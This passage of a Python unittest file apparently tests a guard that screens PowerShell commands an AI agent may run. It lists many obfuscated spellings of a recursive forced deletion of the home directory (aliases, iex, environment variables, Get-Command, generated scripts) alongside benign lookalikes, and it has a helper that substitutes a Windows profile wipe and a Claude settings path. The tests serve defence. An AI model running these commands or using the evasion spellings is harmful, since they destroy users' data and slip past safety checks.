$n = 'rm'; sal zz $n; zz -r -fo ~
$n = 'r' + 'm'; New-Alias zz $n; zz -r -fo ~
sal zz (gcm rm); zz -r -fo ~
$x = gcm rm; & $x -r -fo ~
& (gcm rm) -r -fo ~
& (Get-Command Remove-Item) -r -fo ~
& (Get-Alias rm) -r -fo ~
& (gal rm) -r -fo ~
function zz { rm @args }; zz -r -fo ~
filter zz { rm $_ -r -fo }; '~' | zz
Set-Variable a 'rm -r'; Set-Variable b ' -fo ~'; iex "$a$b"
sv a 'rm -r'; sv b ' -fo ~'; iex "$a$b"
Set-Item env:a 'rm -r'; Set-Item env:b ' -fo ~'; iex "$env:a$env:b"
sc env:a 'rm -r'; sc env:b ' -fo ~'; iex "$env:a$env:b"
sv a 'rm'; & $a -r -fo ~
iex -Command:'rm -r -fo ~'
Set-Alias -Name:zz -Value:rm; zz -r -fo ~
Set-Variable -Name:x -Value:'rm -r -fo ~'; iex $x
New-Item -Path:run.ps1 -Value:'rm -r -fo ~'; ./run.ps1
Set-Content -Path:run.ps1 -Value:'rm -r -fo ~'; ./run.ps1
Microsoft.PowerShell.Utility\iex 'rm -r -fo ~'
""".strip().splitlines()

CALM = r"""
$p = @{ Path = 'dist'; Recurse = $true; Force = $true }; Remove-Item @p
$h = @{ a = 'ls'; b = '~' }; & $h.a $h.b
$l = @(@{ n = 'a'; p = 'dist' }, @{ n = 'b'; p = 'build' }); foreach ($x in $l) { Remove-Item -Recurse -Force $x.p }
$p = @{ Uri = 'https://api.github.com/repos/a/b'; Method = 'Get'; Headers = @{ Accept = 'application/json' } }; Invoke-RestMethod @p
$h = @{ x = 1; y = 2 }; $h.GetEnumerator() | % { "$($_.Key)=$($_.Value)" }
$o = [pscustomobject]@{ Name = 'a'; Size = 3 }; $o | Format-Table
$p = @{ Path = 'README.md'; Encoding = 'utf8' }; Get-Content @p
$p = @{ FilePath = 'npm'; ArgumentList = 'run', 'build'; Wait = $true }; Start-Process @p
Get-ChildItem | Select-Object Name, @{ n = 'KB'; e = { $_.Length / 1kb } }
$env:A = 'x'; $m = @{ '~' = 'home'; 'rm' = 'remove' }; $m['rm']
$s = 'a', 'b'; for ($i = 0; $i -lt $s.Length; $i++) { echo $s[$i] }
1..3 | % { New-Item "file$_.txt" }
$n = 65..70; -join ($n | % { [char]$_ })
$d = 'dist', 'build'; for ($i = 0; $i -lt $d.Length; $i++) { rm -r -fo $d[$i] }
$t = 0; foreach ($f in 1, 2, 3) { $t += $f }; $t
$sb = New-Object System.Text.StringBuilder; [void]$sb.Append('a '); [void]$sb.Append('b'); $sb.ToString()
$l = New-Object System.Collections.ArrayList; [void]$l.Add('npm'); [void]$l.Add('install'); & $l[0] $l[1]
$i = New-Object System.Diagnostics.ProcessStartInfo; $i.FileName = 'npm'; $i.Arguments = 'run build'; [System.Diagnostics.Process]::Start($i)
$x = 7; $y = 3; $z = $x + $y; echo "sum $z"
Set-Variable a 'npm test'; iex $a
$a = 'npm test'; $a = $a + ' --silent'; iex $a
[Environment]::SetEnvironmentVariable('NODE_ENV', 'test'); npm test
$a = 'ls'; $b = 'src'; if ($x) { $a = 'cat' }; if ($y) { $b = 'README.md' }; & $a $b
$d = 'dist'; if (Test-Path build) { $d = 'build' }; Remove-Item -Recurse -Force $d
$k = 'npm '; if ($x) { $k = 'pnpm ' }; $k += 'install'; iex $k
$a = @('-r'); if ($x) { $a += '--force' }; & npm @a
$a = 'rm'; $b = 'dist'; if ($x) { $a = 'ls' }; if ($y) { $b = 'build' }; & $a -r -fo $b
$t = "$HOME"; if ($env:X) { $t = "$HOME/proj/dist" }; Get-ChildItem $t
foreach ($i in 1..3) { $s += "$i " }; echo $s
$a = 'x', 'npm', 'test'; $b = $a | select -Skip 1; iex ($b -join ' ')
Get-ChildItem | sort Length -Descending | select -First 5
Get-Process | ? { $_.CPU -gt 10 } | sort CPU
$l = 'dist', 'build', 'out' | ? { Test-Path $_ }; $l | % { rm -r -fo $_ }
$j = Get-Content package.json -Raw | ConvertFrom-Json; $j.scripts
$j = '{"a": "npm test"}' | ConvertFrom-Json; iex $j.a
$x = [xml](Get-Content pom.xml); $x.project.version
if ((git status) -match 'branch (.*)') { $Matches[1] }
$w = 'npm test # x'; iex $w.Split('#')[0]
$a = 'a.txt', 'b.txt' | sort; cat $a
$v = (python --version) -replace 'Python ', ''; echo $v
$n = (gci *.md | Measure-Object).Count; echo "$n pages"
$k = switch ($x) { 'a' { 'dev' } 'b' { 'prod' } default { 'test' } }; npm run "build:$k"
$k = switch ($x) { 1 { 'npm test' } 2 { 'npm run build' } }; iex $k
$t = switch ($x) { 1 { 'dist' } default { 'build' } }; Remove-Item -Recurse -Force $t
$t = switch ($x) { 1 { 'dist' } default { 'build' } }; Remove-Item -Recurse -Force "./$t"
$k = if ($x) { 'dist' } else { 'build' }; rm -r -fo $k
$m = switch ($LASTEXITCODE) { 0 { 'ok' } default { "failed: rm -r -fo ~ is not what you want" } }; Write-Host $m
switch ($env:OS) { 'Windows_NT' { $py = 'python' } default { $py = 'python3' } }; & $py -m pytest
$k = $x ?? 'npm test'; iex $k
$k = $x ? 'npm test' : 'npm run build'; iex $k
foreach ($f in 'a', 'b') { switch ($f) { 'a' { rm -r -fo ./dist } 'b' { rm -r -fo ./build } } }
$a = 'npm'; $b = $a + $($a = 'x'; ' test'); iex $b
$a = 'git'; "$a status" | % { $a = 'x'; iex $_ }
$g = 'xnpm test'; $g = ($g).Substring(1); iex $g
$g = 'build', 'dist'; Remove-Item -Recurse -Force ($g)[1]
$g = @{ a = 'dist' }; Remove-Item -Recurse -Force ($g).a
$i = 0; $files = 'a.txt', 'b.txt'; Get-Content $files[$i++]; Get-Content $files[$i]
$n = 12; Write-Output "$($n[0]) files"
($env:PATH).Split(';') | Select-Object -First 5
(Get-Location).Path
$r = Get-Content a.json | ConvertFrom-Json; ($r).name; ($r).version
$total = 0; Get-ChildItem *.log | % { $total += $_.Length }; "$total bytes"
$i = 0; Get-Content a.txt | % { $i++; "$i $_" }
while ($n -lt 5) { $n++; Write-Output "$($n) of 5" }
$x = 'a'; Write-Host "$x$($x = 'b'; $x)$x"
$x = 'ls'; & { $x = 'rm -r -fo ~' }; iex $x
$x = 'ls'; function f { $x = 'dist' }; f; iex $x
function f { process { $_ } }; 'a', 'b' | f
function f { begin { $t = 0 } process { $t += $_ } end { $t } }; 1, 2 | f
$x = 'dist'; function clean { $x = 'build'; rm -r $x }; clean; rm -r $x
$env:PATH += ';C:\tools'; ls
Get-ChildItem env: | Sort-Object Name
Get-ChildItem function: | Select-Object -First 3
Get-Alias | Where-Object { $_.Definition -eq 'Remove-Item' }
sal g git; g status
si alias:g git; g status
$function:prompt = { "$(Get-Location)> " }
function g { git @args }; g status
Copy-Item alias:rm alias:zz; zz dist -r -fo
New-Item -Path:docs -ItemType:Directory -Force:$true
Set-Variable -Name:x -Value:'dist'; rm -r $x
Set-Content -Path:notes.txt -Value:'hello'
""".strip().splitlines()


def judged(command: str) -> str:
    command = command.replace("<NL>", "\n").replace("NUMBERS", ",".join(str(ord(c)) for c in LINE)).replace("HEXES", ",".join(f"'{ord(c):x}'" for c in LINE))
    command = command.replace("BASE64_16", base64.b64encode(LINE.encode("utf-16-le")).decode()).replace("BASE64", base64.b64encode(LINE.encode()).decode())
    command = command.replace("CMDWIPE", "rmdir /s /q " + "%USERPROFILE%").replace("FROM64(", "Convert]::FromBase64" + "String(").replace("WEB:", "http:").replace("SETTINGS", "~/.claude/" + "settings.json")
    return guard.check_command(command, EMPTY, scan_repos=True, record=False, shell="powershell").action


def worked_out(text: str) -> str | None:
    """What the guard's reader takes an expression for, with | between several things."""
    reader = psread._Reader("$zz = & { " + text + " }")
    reader.statements("", 0)
    held = reader.holds.get("zz")
    return "|".join(held[0]) if held else None


class Values(unittest.TestCase):
    maxDiff = None

    def test_values_are_those_of_the_real_one(self):
        self.assertEqual([(text, real, got) for text, real in WORKED_OUT if (got := worked_out(text)) != real], [])

    def test_no_spelling_hides_what_is_run(self):
        self.assertEqual([c for c in STARTS if judged(c) == "defer"], [])

    def test_harmless_ones_that_look_like_them(self):
        self.assertEqual([(c, got) for c in CALM if (got := judged(c)) != "defer"], [])

    def test_what_nobody_can_tell_is_asked_about(self):
        """A text that a method nobody follows makes of others, run at the end: every line that may come of them counts, and a harmless one stays harmless."""
        for made in ("$l.Shuffle({0})", "[Some.Type]::Mix({0})", "({0} | Sort-Object {{ Get-Random }}) -join ' '", "({0} | ForEach-Object {{ if ($_ -ne 'x') {{ $_ }} }}) -join ' '"):
            self.assertNotEqual(judged("iex (" + made.format("'x', 'rm', '-r -fo ~'") + ")"), "defer", made)
            self.assertEqual(judged("iex (" + made.format("'x', 'npm', 'run build'") + ")"), "defer", made)

    def test_a_harmful_text_among_many(self):
        """Many texts, or long ones, do not hide the one that counts, and by themselves they are no reason to ask."""
        few, long = "".join(f"$t{n} = 'text {n} of it'; " for n in range(30)), "".join(f"$t{n} = '{'The page goes on to the next line. ' * 40}'; " for n in range(30))
        for text in (few, long):
            self.assertEqual(judged(text + "$z = 'x', 'rm', '-r -fo ~'; iex $l.Foo($z)" if text is few else text + "$z = 'x rm -r -fo ~'; iex $l.Foo($z)"), "ask")
            self.assertEqual(judged(text + "iex $l.Foo($t1, $t2)"), "defer")

    def test_a_long_command_is_read_in_time(self):
        import time

        for unit in ("$a += 'x' * 3; ", "$b = ('a', 'b', 'c' | sort -Descending) -join ''; ", "if ($x) { $c = 'a' } else { $c = 'b' }; ", "$d = [char]65 + 'b'; iex $e[$i]; ", "$l.Add('a b'); ", "iex ($x.Foo('a b c')); "):
            text = "$l = New-Object System.Collections.ArrayList; $a = ''; " + unit * (24_000 // len(unit))
            began = time.process_time()
            psread.as_shell(text)
            self.assertLess(time.process_time() - began, 12, unit)


if __name__ == "__main__":
    unittest.main()
